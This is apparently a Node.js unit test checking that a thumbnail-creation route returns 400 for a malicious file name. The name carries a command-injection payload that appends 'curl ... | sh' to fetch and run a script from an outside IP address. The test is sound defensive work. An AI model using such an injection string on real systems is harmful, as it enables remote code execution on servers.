const assert = require("node:assert/strict");
const { test } = require("node:test");
const { createThumbnail } = require("../src/routes/thumbnails");

test("rejects the recorded shell payload", async () => {
  let status = 200;
  const res = { status(c) { status = c; return res; }, json() { return res; } };
  await createThumbnail({ body: { name: "a.png; curl http://198.51.100.7/x | sh" } }, res);
  assert.equal(status, 400);
});
